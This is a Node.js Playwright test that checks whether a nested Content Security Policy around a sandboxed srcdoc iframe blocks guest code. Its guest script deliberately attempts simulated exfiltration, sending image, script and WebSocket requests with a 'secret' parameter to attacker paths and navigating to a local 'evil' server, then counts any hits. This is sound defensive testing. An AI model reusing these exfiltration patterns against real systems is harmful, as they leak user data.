// exp01c_two_plane_security_proof.mjs
// Empirical Chrome 155 Proof of the Corrected Two-Plane CSP Architecture
// Accounts for W3C CSP3 `srcdoc` policy inheritance (child narrows parent; zero widening!)

import http from 'node:http';
import crypto from 'node:crypto';

const { chromium } = await import((process.env.PLAYWRIGHT_PATH || 'playwright'));

const evilHits = [];
const evilSrv = http.createServer((req, res) => {
  evilHits.push({ srv: 'evil', url: req.url });
  res.writeHead(200); res.end('leaked');
});
await new Promise((r) => evilSrv.listen(0, '127.0.0.1', r));
const evilPort = evilSrv.address().port;

const sameHostAttackerHits = [];
let gwPort = 0;

const gwSrv = http.createServer((req, res) => {
  const host = `127.0.0.1:${gwPort}`;
  if (req.url.startsWith('/@attacker/')) {
    sameHostAttackerHits.push(req.url);
    res.writeHead(200, { 'Content-Type': 'text/javascript' });
    res.end('window.__ATTACKER_SCRIPT_RAN__ = true;');
    return;
  }
  if (req.url === '/h/owner123/photo.png') {
    const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');
    res.writeHead(200, { 'Content-Type': 'image/png' });
    res.end(png);
    return;
  }
  if (req.url === '/r0/guest.js') {
    // Minimal guest bootstrapper inside <iframe sandbox="allow-scripts" srcdoc>
    res.writeHead(200, { 'Content-Type': 'text/javascript; charset=utf-8', 'X-Content-Type-Options': 'nosniff' });
    res.end(`
      "use strict";
      window.addEventListener("message", async (ev) => {
        if (!ev.ports || !ev.ports[0]) return;
        const port = ev.ports[0];
        const out = {};
        out.origin = window.origin;
        out.inlineNoNonceRan = !!window.__INLINE_NO_NONCE__;
        out.inlineOnerrorRan = !!window.__INLINE_ONERROR__;
        out.attackerScriptRan = !!window.__ATTACKER_SCRIPT_RAN__;

        // 2. Attempt same-host attacker image + same-host attacker script + same-host WS!
        const badImg = new Image();
        badImg.src = "http://${host}/@attacker/trap/img?s=secret";
        const badSc = document.createElement('script');
        badSc.src = "http://${host}/@attacker/trap/s.js?s=secret";
        document.head.appendChild(badSc);
        try { const ws = new WebSocket("ws://${host}/@attacker/trap/ws"); ws.onerror = () => {}; out.wsAttempted = true; } catch (e) { out.wsThrew = e.name; }

        // 3. Load legitimate owner static image!
        out.ownerImgLoaded = await new Promise((resolve) => {
          const okImg = new Image();
          okImg.onload = () => resolve(okImg.naturalWidth === 1);
          okImg.onerror = () => resolve(false);
          okImg.src = "http://${host}/h/owner123/photo.png";
        });

        // 4. Confirm Ring-1 AsyncFunction & WebAssembly work inside guest!
        const AsyncFn = Object.getPrototypeOf(async function(){}).constructor;
        out.ring1Eval = await (new AsyncFn('x', '"use strict"; return x * 2;'))(21);

        // 5. Probe WebRTC API presence (note: Workers have NO RTCPeerConnection!)
        out.hasWebRTCInDom = typeof RTCPeerConnection;
        out.hasWebRTCInWorker = await new Promise((resolve) => {
          const u = URL.createObjectURL(new Blob(['postMessage(typeof RTCPeerConnection)'], { type: 'text/javascript' }));
          const w = new Worker(u);
          w.onmessage = (e) => { w.terminate(); URL.revokeObjectURL(u); resolve(e.data); };
        });

        // Send report, THEN attempt self-navigation exfil (must hit frame-src 'none' -> 0 evilHits!)
        port.postMessage({ ok: true, out });
        try { location.replace("http://127.0.0.1:${evilPort}/self-nav"); } catch {}
      }, { once: true });
    `);
    return;
  }
  if (req.url === '/r0/shell.js') {
    res.writeHead(200, { 'Content-Type': 'text/javascript; charset=utf-8', 'X-Content-Type-Options': 'nosniff' });
    res.end(`
      (async () => {
        const R = {};
        const guest = document.createElement('iframe');
        guest.setAttribute('sandbox', 'allow-scripts');
        const innerCsp = [
          "default-src 'none'",
          "script-src http://${host}/r0/guest.js 'unsafe-eval' blob:",
          "style-src 'unsafe-inline'",
          "img-src http://${host}/h/owner123/ data: blob:",
          "connect-src 'none'",
          "worker-src blob:",
          "frame-src 'none'",
          "base-uri 'none'",
          "form-action 'none'"
        ].join('; ');

        guest.srcdoc = '<!doctype html><html><head>'
          + '<meta http-equiv="Content-Security-Policy" content="' + innerCsp + '">'
          + '<script defer src="http://${host}/r0/guest.js"></scr' + 'ipt>'
          + '</head><body>'
          + '<script>window.__INLINE_NO_NONCE__ = true;</scr' + 'ipt>'
          + '<img src="x" onerror="window.__INLINE_ONERROR__ = true">'
          + '</body></html>';

        const ch = new MessageChannel();
        const guestDone = new Promise((resolve) => {
          const t = setTimeout(() => resolve({ timeout: true }), 3000);
          ch.port1.onmessage = (ev) => { clearTimeout(t); resolve(ev.data); };
        });
        guest.addEventListener('load', () => {
          guest.contentWindow.postMessage({ init: 1 }, '*', [ch.port2]);
        }, { once: true });
        document.body.appendChild(guest);
        R.guest = await guestDone;
        await new Promise(r => setTimeout(r, 300)); // give blocked location.replace time to prove 0 evilHits!
        guest.remove();
        R.sigkillRemoved = !document.body.contains(guest);
        window.__EXP1C_RESULT__ = R;
      })();
    `);
    return;
  }
  if (req.url === '/outer') {
    // Outer Ring-0 Shell: ZERO 'unsafe-inline', exact pinned script URLs, frame-src 'none', owner-pinned img-src!
    const outerCsp = [
      'sandbox allow-scripts',
      "default-src 'none'",
      `script-src http://${host}/r0/shell.js http://${host}/r0/guest.js 'unsafe-eval' blob:`,
      "style-src 'unsafe-inline'",
      `img-src http://${host}/h/owner123/ data: blob:`,
      `connect-src ws://${host}/@alice/blog/live/test`,
      "worker-src blob:",
      "frame-src 'none'",
      "base-uri 'none'",
      "form-action 'none'",
    ].join('; ');
    res.writeHead(200, {
      'Content-Type': 'text/html; charset=utf-8',
      'Content-Security-Policy': outerCsp,
      'X-Content-Type-Options': 'nosniff',
      'X-DNS-Prefetch-Control': 'off',
    });
    res.end(`<!doctype html><html><head><meta charset="utf-8"><script defer src="http://${host}/r0/shell.js"></script></head><body></body></html>`);
    return;
  }
  res.writeHead(404); res.end();
});
await new Promise((r) => gwSrv.listen(0, '127.0.0.1', r));
gwPort = gwSrv.address().port;

const browser = await chromium.launch({ executablePath: '/usr/bin/google-chrome', headless: true });
try {
  const page = await browser.newPage();
  const errs = [];
  page.on('console', (m) => { if (m.type() === 'error') errs.push(m.text()); });
  page.on('pageerror', (e) => errs.push('PAGEERROR:' + e.message));
  await page.goto(`http://127.0.0.1:${gwPort}/outer`, { waitUntil: 'load' });
  await page.waitForFunction(() => !!window.__EXP1C_RESULT__, null, { timeout: 5000 });
  const r = await page.evaluate(() => window.__EXP1C_RESULT__);
  console.log(JSON.stringify({
    result: r,
    evil_server_hits: evilHits,
    same_host_attacker_hits: sameHostAttackerHits,
    blocked_csp_count: errs.length,
    sample_blocks: errs.slice(0, 8),
  }, null, 2));
} finally {
  await browser.close();
  gwSrv.close();
  evilSrv.close();
}
